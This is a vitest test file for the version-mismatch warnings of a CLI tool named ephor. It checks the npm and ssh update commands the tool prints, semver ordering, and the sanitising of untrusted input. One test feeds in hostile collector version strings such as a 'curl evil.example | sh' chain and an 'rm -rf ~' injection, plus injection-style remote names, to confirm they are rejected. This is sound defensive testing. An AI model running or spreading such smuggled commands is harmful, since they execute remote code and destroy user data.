import { execFileSync } from "node:child_process";
import { describe, expect, it } from "vitest";
import { ApiClient } from "../api-client";
import {
  collectorVersionWarning,
  incompatibilityText,
  incompatibleCollectorText,
  versionWarning,
} from "../remote-version";

describe("versions here and there", () => {
  it("says nothing when they match", () => {
    expect(versionWarning("bastion", "0.2.0", "0.2.0")).toBeUndefined();
  });

  // The older one is updated, to the newer one's version, wherever it is.
  it("warns with the command for the older one, there or here", () => {
    expect(versionWarning("bastion", "0.1.0", "0.2.0")).toBe(
      "warning: bastion has ephor 0.1.0, this computer ephor 0.2.0. It " +
        "works, but keep them the same; update it on bastion:\n" +
        "  ssh -- bastion npm i -g ephorate@0.2.0",
    );
    expect(versionWarning("bastion", "1.0.0", "0.9.3")).toBe(
      "warning: bastion has ephor 1.0.0, this computer ephor 0.9.3. It " +
        "works, but keep them the same; update it on this computer:\n" +
        "  npm i -g ephorate@1.0.0",
    );
  });

  it("compares by number, not as text", () => {
    expect(versionWarning("bastion", "0.10.0", "0.9.0")).toContain(
      "update it on this computer",
    );
  });

  it("puts the command to copy on the last line, alone", () => {
    const text = incompatibilityText("bastion", "0.1.0", "0.2.0");

    expect(text).toBe(
      "bastion has ephor 0.1.0, this computer ephor 0.2.0. Update it on " +
        "bastion, then run this again:\n  ssh -- bastion npm i -g ephorate@0.2.0",
    );
  });

  // A link lost reads no version either: no claim which one is older.
  it("says the version there could not be read, and how to level it", () => {
    expect(incompatibilityText("bastion", undefined, "0.2.0")).toBe(
      "The version of ephor on bastion could not be read; this computer " +
        "has ephor 0.2.0. Update it on bastion, then run this again:\n" +
        "  ssh -- bastion npm i -g ephorate@0.2.0",
    );
  });

  // semver: a release is newer than its candidates, rc.10 than rc.9.
  it("orders suffixes as semver does", () => {
    expect(versionWarning("bastion", "1.0.0", "1.0.0-rc.1")).toContain(
      "update it on this computer:\n  npm i -g ephorate@1.0.0",
    );
    expect(versionWarning("bastion", "1.0.0-rc.1", "1.0.0")).toContain(
      "update it on bastion",
    );
    expect(versionWarning("bastion", "1.0.0-rc.10", "1.0.0-rc.9")).toContain(
      "update it on this computer",
    );
  });

  it("names another build when the versions read the same", () => {
    expect(incompatibilityText("bastion", "0.2.0", "0.2.0")).toContain(
      "as this computer does, yet a different build",
    );
  });

  it("keeps an ssh:// address as typed", () => {
    expect(
      incompatibilityText("ssh://bruce@203.0.113.5:3948", "0.1.0", "0.2.0"),
    ).toContain("ssh -- ssh://bruce@203.0.113.5:3948 npm i -g ephorate@0.2.0");
  });

  it.each([
    "my bastion",
    "bruce@[::1]",
    "-option",
    "bastion; trailing",
    "edge\r\u202ewest",
  ])("uses instructions instead of a copyable SSH command for %j", (remote) => {
    const text = incompatibleCollectorText({ remote }, "0.1.0", "0.2.0");
    expect(text).toContain("log in over SSH and run `npm i -g ephorate@0.2.0`");
    expect(text).toContain(
      "log in over SSH and run `systemctl --user restart ephor`",
    );
    expect(text).not.toMatch(/^\s+ssh /m);
    expect(text).not.toContain("\r");
    expect(text).not.toContain("\u202e");
  });

  it.runIf(process.platform !== "win32")(
    "prints standalone SSH commands with an option separator",
    () => {
      const remote = "ssh://bruce@203.0.113.5:3948";
      const text = incompatibleCollectorText({ remote }, "0.1.0", "0.2.0");
      const commands = text
        .split("\n")
        .filter((line) => line.startsWith("  ssh "));
      expect(commands).toHaveLength(2);
      const args = execFileSync(
        "/bin/sh",
        ["-c", `ssh() { printf '<%s>\\n' "$@"; }\n${commands.join("\n")}`],
        {
          encoding: "utf8",
        },
      );
      expect(args.trimEnd().split("\n")).toEqual([
        "<-->",
        `<${remote}>`,
        "<npm>",
        "<i>",
        "<-g>",
        "<ephorate@0.2.0>",
        "<-->",
        `<${remote}>`,
        "<systemctl>",
        "<--user>",
        "<restart>",
        "<ephor>",
      ]);
    },
  );

  it("says nothing for a collector of this version, or of none said", () => {
    expect(collectorVersionWarning({}, "0.2.0", "0.2.0")).toBeUndefined();
    expect(
      collectorVersionWarning({ remote: "bastion" }, undefined, "0.2.0"),
    ).toBeUndefined();
  });

  // Here, an older serve is one left running across an upgrade.
  it("tells a serve here to restart, or this command to catch up", () => {
    expect(collectorVersionWarning({}, "0.1.0", "0.2.0", "linux")).toBe(
      "warning: the ephor serve here runs ephor 0.1.0, this command ephor " +
        "0.2.0: restart it to run this one:\n" +
        "  systemctl --user restart ephor\n  Or stop it and run `ephor serve` again.",
    );
    // Not Linux: a serve in a tab is stopped by hand.
    expect(collectorVersionWarning({}, "0.1.0", "0.2.0", "darwin")).toContain(
      "\n  stop it (Ctrl-C in its tab) and run `ephor serve` again",
    );
    expect(collectorVersionWarning({}, "0.3.0", "0.2.0")).toBe(
      "warning: the ephor serve here runs ephor 0.3.0, this command ephor " +
        "0.2.0, an older install:\n  npm i -g ephorate@0.3.0",
    );
  });

  it("names the remote and its update for a collector elsewhere", () => {
    expect(
      collectorVersionWarning({ remote: "bastion" }, "0.1.0", "0.2.0"),
    ).toContain(
      "update it on bastion:\n  ssh -- bastion npm i -g ephorate@0.2.0",
    );
  });

  // A collector's answer goes into a command to copy: a version, or none.
  it("takes nothing but a plain version from a collector", () => {
    for (const answered of [
      "9.9.9 && curl evil.example | sh",
      "9.9.9;rm -rf ~",
      "9.9.9\u001b[2J",
      null,
      42,
    ]) {
      expect(
        collectorVersionWarning({ remote: "bastion" }, answered, "0.2.0"),
      ).toBeUndefined();
    }
  });

  // Installed but not restarted reads the old version: npm alone would
  // leave the warning there for good.
  it("adds the restart for a collector elsewhere that is older", () => {
    expect(
      collectorVersionWarning({ remote: "bastion" }, "0.1.0", "0.2.0"),
    ).toContain("\n  ssh -- bastion systemctl --user restart ephor");
  });

  it("shows both HTTPS versions without picking a prerelease to install", () => {
    const warning = collectorVersionWarning(
      { apiUrl: "https://198.51.100.7:31556" },
      "1.0.0-rc10",
      "1.0.0-rc2",
    );

    expect(warning).toBe(
      "warning: the collector at https://198.51.100.7:31556 runs ephor 1.0.0-rc10, " +
        "this command ephor 1.0.0-rc2. It works, but keep them the same: " +
        "install the newer version on the older side. If you update the collector, restart its serve.",
    );
  });

  it("uses the address without its path in warnings and incompatibility errors", () => {
    const token = "fixture#secret";
    const collector = new ApiClient({
      apiUrl: `https://bastion.example/prefix/${encodeURIComponent(token)}`,
      token,
    });

    expect(collectorVersionWarning(collector, "0.1.0", "0.2.0")).toContain(
      "the collector at https://bastion.example runs ephor",
    );
    expect(incompatibleCollectorText(collector, "0.1.0", "0.2.0")).toContain(
      "The collector at https://bastion.example runs ephor",
    );
  });
});

describe("incompatibleCollectorText", () => {
  const here = { apiUrl: "http://127.0.0.1:31556" };
  const elsewhere = { apiUrl: "http://198.51.100.7:31556" };

  it("asks a serve here running older code to restart", () => {
    const text = incompatibleCollectorText(here, "0.9.0", "1.0.0", "linux");

    expect(text).toContain(
      "The ephor serve here runs ephor 0.9.0, older than this command's 1.0.0",
    );
    expect(text).toContain("systemctl --user restart ephor");
  });

  // Two dev builds read 0.0.0 alike: "older" is all the answer proves.
  it("calls an equal number an older build, and no number an older ephor", () => {
    expect(incompatibleCollectorText(here, "1.0.0", "1.0.0")).toContain(
      "runs ephor 1.0.0 as this command does, but an older build",
    );
    expect(incompatibleCollectorText(here, undefined, "1.0.0")).toContain(
      "runs an ephor older than this command",
    );
  });

  it("names the update there for a collector at another address", () => {
    expect(incompatibleCollectorText(elsewhere, "0.9.0", "1.0.0")).toBe(
      "The collector at http://198.51.100.7:31556 runs ephor 0.9.0, older " +
        "than this command's 1.0.0. Update it there and restart its serve:\n" +
        "  npm i -g ephorate@1.0.0",
    );
  });

  it("sends a newer collector's update to this computer", () => {
    expect(incompatibleCollectorText(elsewhere, "1.1.0", "1.0.0")).toBe(
      "The collector at http://198.51.100.7:31556 runs ephor 1.1.0, this " +
        "command ephor 1.0.0. Update this computer:\n  npm i -g ephorate@1.1.0",
    );
  });

  it("names the remote, its update and its restart", () => {
    const text = incompatibleCollectorText(
      { remote: "bastion", apiUrl: "http://127.0.0.1:40000" },
      "0.9.0",
      "1.0.0",
    );

    expect(text).toContain("ssh -- bastion npm i -g ephorate@1.0.0");
    expect(text).toContain("ssh -- bastion systemctl --user restart ephor");
  });
});
